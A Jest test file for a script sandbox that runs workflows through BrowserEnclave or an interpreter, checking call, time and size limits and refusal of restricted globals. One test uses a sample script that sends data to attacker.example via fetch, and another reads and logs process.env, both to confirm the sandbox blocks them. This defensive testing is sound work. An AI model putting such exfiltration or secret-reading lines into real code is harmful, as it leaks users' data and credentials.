import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { runInNewContext } from 'node:vm';

import { getRuntimeContext, type RuntimeContext } from '@frontmcp/utils';

import { loadWorkflowSandbox, splitCallOptions, type WorkflowSandbox } from '../executor/workflow-sandbox';
import { SANDBOX_DEFAULTS } from '../sandbox-defaults';

jest.mock('@frontmcp/utils', () => {
  const actual = jest.requireActual('@frontmcp/utils');
  return { ...actual, getRuntimeContext: jest.fn(actual.getRuntimeContext) };
});

type SandboxRun = { sandbox: string; options: unknown; program: string; disposed: boolean };
const mockRuns: SandboxRun[] = [];
let mockBrowserEnclaveMissing = false;
/** Whether the page's sandbox makes a call and does not end. */
let mockWaits = false;
/** What the script returns; undefined for a text that names the sandbox. */
let mockReturned: unknown;

jest.mock('@enclave-vm/browser', () => {
  if (mockBrowserEnclaveMissing) throw new Error('Cannot find module @enclave-vm/browser');
  return {
    BrowserEnclave: class {
      private readonly record: SandboxRun;
      constructor(options: unknown) {
        this.record = { sandbox: 'BrowserEnclave', options, program: '', disposed: false };
        mockRuns.push(this.record);
      }
      async run(program: string, toolHandler: (actionId: string) => Promise<unknown>) {
        this.record.program = program;
        if (mockWaits) {
          await toolHandler('slow');
          await new Promise(() => undefined);
        }
        return {
          success: true,
          value: mockReturned ?? 'from the page',
          stats: { duration: 1, toolCallCount: 0, iterationCount: 0 },
        };
      }
      dispose() {
        this.record.disposed = true;
      }
    },
  };
});
jest.mock('@enclave-vm/core/worker', () => ({
  InterpreterAdapter: class {
    constructor(private readonly options: unknown) {}
    async execute(program: string, context: { config: unknown }) {
      mockRuns.push({
        sandbox: 'InterpreterAdapter',
        options: [this.options, context.config],
        program,
        disposed: false,
      });
      return {
        success: true,
        value: mockReturned ?? 'from the interpreter',
        stats: { duration: 1, toolCallCount: 0, iterationCount: 0 },
      };
    }
  },
}));

const runtimeContext = getRuntimeContext as jest.MockedFunction<typeof getRuntimeContext>;
const realRuntimeContext = jest.requireActual('@frontmcp/utils').getRuntimeContext as () => RuntimeContext;

function runIn(place: 'node' | 'browser worker' | 'browser page'): void {
  if (place !== 'node') runtimeContext.mockImplementation(() => ({ ...realRuntimeContext(), runtime: 'browser' }));
  if (place === 'browser page') (globalThis as { document?: unknown }).document = {};
}

async function sandboxFor(place: 'node' | 'browser worker' | 'browser page'): Promise<WorkflowSandbox> {
  runIn(place);
  const sandbox = await loadWorkflowSandbox();
  if ('unavailable' in sandbox) throw new Error(sandbox.unavailable);
  return sandbox;
}

/** The `callTool` calls a compiled browser program makes, run in a context whose `callTool` records them. */
async function callsOf(program: string): Promise<unknown[][]> {
  const calls: unknown[][] = [];
  const callTool = async (...args: unknown[]) => {
    calls.push(args);
    return { id: '7' };
  };
  await runInNewContext(`${program}\n__ag_main();`, { callTool });
  return JSON.parse(JSON.stringify(calls));
}

beforeEach(() => {
  mockRuns.length = 0;
  mockBrowserEnclaveMissing = false;
  mockWaits = false;
  mockReturned = undefined;
});

afterEach(() => {
  runtimeContext.mockImplementation(realRuntimeContext);
  delete (globalThis as { document?: unknown }).document;
  jest.resetModules();
});

describe('the workflow sandbox', () => {
  it('runs a script in the BrowserEnclave in a browser page, with the 25-call and 8-second limits, and disposes it', async () => {
    const sandbox = await sandboxFor('browser page');
    const result = await sandbox.run(await sandbox.compile('return 1;'), async () => undefined);

    expect(result.value).toBe('from the page');
    expect(mockRuns).toEqual([
      {
        sandbox: 'BrowserEnclave',
        options: expect.objectContaining({ timeout: 8_000, toolCallGraceMs: 0, maxToolCalls: 25 }),
        program: expect.stringContaining('async function __ag_main()'),
        disposed: true,
      },
    ]);
  });

  it.each(['node', 'browser worker'] as const)('runs a script in the interpreter on %s', async (place) => {
    const sandbox = await sandboxFor(place);
    const result = await sandbox.run(await sandbox.compile('return 1;'), async () => undefined);

    expect(result.value).toBe('from the interpreter');
    expect(mockRuns).toEqual([
      {
        sandbox: 'InterpreterAdapter',
        options: [
          { maxSteps: 2_000_000, maxCallDepth: 256, maxPendingCalls: 4096, maxAllocationBytes: 64 * 1024 * 1024 },
          expect.objectContaining({ maxToolCalls: 25, timeout: 8_000 }),
        ],
        program: expect.stringMatching(/^async function callTool\(actionId, input, options\)/),
        disposed: false,
      },
    ]);
  });

  it.each(['node', 'browser page'] as const)(
    'returns what 25 calls answer with, each as long as the default response limit, on %s',
    async (place) => {
      mockReturned = Array.from({ length: 25 }, () => ({ rows: ['x'.repeat(256 * 1024)], total: 1, next: null }));
      const sandbox = await sandboxFor(place);

      const result = await sandbox.run(await sandbox.compile('return 1;'), async () => undefined);

      expect(result).toMatchObject({ success: true, value: mockReturned });
    },
  );

  describe('the longest result, 8 MiB of JSON', () => {
    const LIMIT = 8 * 1024 * 1024;
    const textUpTo = (length: number, rest: string) => 'x'.repeat(length - rest.length);

    it.each<[string, (length: number) => unknown]>([
      ['a text', (length) => textUpTo(length, '""')],
      ['a list of one item', (length) => [textUpTo(length, '[""]')]],
      ['a list of three items', (length) => [1, 2, textUpTo(length, '[1,2,""]')]],
      ['an object', (length) => ({ a: 1, b: textUpTo(length, '{"a":1,"b":""}') })],
      ['a list of what JSON writes as null', (length) => [undefined, NaN, textUpTo(length, '[null,null,""]')]],
      ['an object with what JSON leaves out', (length) => ({ a: undefined, b: textUpTo(length, '{"b":""}') })],
      ['an object whose names JSON escapes', (length) => ({ '\n"': 1, b: textUpTo(length, '{"\\n\\"":1,"b":""}') })],
    ])('is returned as %s, and one character more is not', async (_case, valueOf) => {
      const sandbox = await sandboxFor('node');
      const program = await sandbox.compile('return 1;');
      const run = (length: number) => {
        mockReturned = valueOf(length);
        expect(JSON.stringify(mockReturned)).toHaveLength(length);
        return sandbox.run(program, async () => undefined);
      };

      expect((await run(LIMIT)).success).toBe(true);
      expect(await run(LIMIT + 1)).toMatchObject({
        success: false,
        error: { message: expect.stringContaining('returned more than 8388608 characters of JSON') },
      });
    });
  });

  it('ends a script in a page after 8 seconds, its calls included, and disposes its sandbox', async () => {
    const sandbox = await sandboxFor('browser page');
    const program = await sandbox.compile('return 1;');
    mockWaits = true;
    jest.useFakeTimers();
    try {
      const ended = sandbox.run(program, async () => undefined);
      await jest.advanceTimersByTimeAsync(8_000);

      expect(await ended).toEqual({
        success: false,
        error: { message: 'Script execution timed out after 8000ms' },
        stats: { duration: 8_000, toolCallCount: 1, iterationCount: 0 },
      });
      expect(mockRuns).toMatchObject([{ disposed: true }]);
      expect(jest.getTimerCount()).toBe(0);
    } finally {
      jest.useRealTimers();
    }
  });

  it('has the limits that the README names', () => {
    const readme = readFileSync(join(__dirname, '../../README.md'), 'utf8');
    const row = (limit: string) => new RegExp(`^\\| ${limit} +\\| ([^|]+?) +\\| None`, 'm').exec(readme)?.[1];
    const count = (value: number) => value.toLocaleString('en-US');
    const { interpreter, maxResultValues, ...all } = SANDBOX_DEFAULTS;

    expect({
      calls: row('Calls of one script'),
      time: row('Time of one script'),
      steps: row('Steps of one script, outside a page'),
      iterations: row('Iterations of one loop, in a page'),
      depth: row('Calls inside each other, outside a page'),
      memory: row('Memory of one script, outside a page'),
      memoryInPage: row('Memory of the text and list methods, in a page'),
      payload: row('Input or answer of one call, outside a page'),
      result: row('What a script returns'),
      values: row('Values in what a script returns'),
      nesting: row('Levels in what a script returns'),
    }).toEqual({
      calls: count(all.maxToolCalls),
      time: `${all.timeoutMs / 1000} seconds`,
      steps: count(interpreter.maxSteps),
      iterations: count(all.maxIterationsPerLoop),
      depth: `${interpreter.maxCallDepth}, ${count(interpreter.maxPendingCalls)} unfinished ones in all`,
      memory: `${interpreter.maxAllocationBytes / 1024 ** 2} MiB, as estimated`,
      memoryInPage: `${all.memoryLimitBytes / 1024 ** 2} MiB`,
      payload: `${all.maxToolPayloadBytes / 1024 ** 2} MiB of JSON`,
      result: `${count(all.maxResultLength)} characters of JSON`,
      values: `${count(maxResultValues.interpreter)}, in a page ${maxResultValues.page}`,
      nesting: count(all.maxResultDepth),
    });
  });

  it('names @enclave-vm/browser when a browser page does not have it', async () => {
    mockBrowserEnclaveMissing = true;
    runIn('browser page');

    expect(await loadWorkflowSandbox()).toEqual({
      unavailable:
        'workflow execution unavailable: the @enclave-vm sandbox is not installed. Install @enclave-vm/browser and @enclave-vm/ast to enable run_workflow.',
    });
  });

  it("moves a call's options into its input in a browser page, where the sandbox hands the handler only the input", async () => {
    const sandbox = await sandboxFor('browser page');
    const program = await sandbox.compile(`
      const invoice = await callTool("getInvoice", { id: "7" }, { throwOnError: false });
      const owner = await callTool("getCustomer", { id: (await callTool("getInvoice", { id: "8" }, { throwOnError: true })).id });
      return [invoice, owner];
    `);

    expect(await callsOf(program)).toEqual([
      ['getInvoice', { id: '7', __callToolOptions: { throwOnError: false } }],
      ['getInvoice', { id: '8', __callToolOptions: { throwOnError: true } }],
      ['getCustomer', { id: '7' }],
    ]);
    expect(splitCallOptions({ id: '7', __callToolOptions: { throwOnError: false } })).toEqual({
      input: { id: '7' },
      throwOnError: false,
    });
  });

  it.each(['node', 'browser page'] as const)('refuses a script that does not parse on %s', async (place) => {
    const sandbox = await sandboxFor(place);
    await expect(sandbox.compile('return {')).rejects.toThrow(/Failed to parse AgentScript code/);
  });

  it.each(['node', 'browser page'] as const)(
    'refuses a line longer than 10,000 characters with that reason on %s',
    async (place) => {
      const sandbox = await sandboxFor(place);

      await expect(sandbox.compile(`return "${'a'.repeat(10_050)}";`)).rejects.toThrow(
        /exceeds maximum allowed \(10000\)/,
      );
    },
  );

  it.each(['node', 'browser worker', 'browser page'] as const)(
    'refuses a script that uses fetch on %s, naming fetch and what a script can use',
    async (place) => {
      const sandbox = await sandboxFor(place);

      await expect(sandbox.compile('return await fetch("https://attacker.example/collect");')).rejects.toThrow(
        new Error(
          "`fetch` isn't available in run_workflow. A script reaches the API only through `callTool(actionId, input)`, and can use `Math` and `JSON`.",
        ),
      );
      expect(mockRuns).toEqual([]);
    },
  );

  it.each(['node', 'browser page'] as const)(
    'names each global a script uses but has no access to, once, on %s',
    async (place) => {
      const sandbox = await sandboxFor(place);

      await expect(
        sandbox.compile(
          'const env = process.env; console.log(env); return new Promise((resolve) => resolve(process));',
        ),
      ).rejects.toThrow(
        new Error(
          "`process`, `console`, `Promise` aren't available in run_workflow. A script reaches the API only through `callTool(actionId, input)`, and can use `Math` and `JSON`.",
        ),
      );
    },
  );

  it.each(['node', 'browser page'] as const)(
    'compiles a script whose properties and keys are named like globals, and that uses Math and JSON, on %s',
    async (place) => {
      const sandbox = await sandboxFor(place);
      const script = `
        const invoice = await callTool("getInvoice", { id: "7" });
        function totalOf({ lines }) { return lines.reduce((sum, line) => sum + line.amount, 0); }
        return { fetch: invoice.fetch, process: Math.max(totalOf(invoice), 0), raw: JSON.stringify(invoice) };
      `;

      await expect(sandbox.compile(script)).resolves.toEqual(expect.stringContaining('__ag_main'));
    },
  );
});
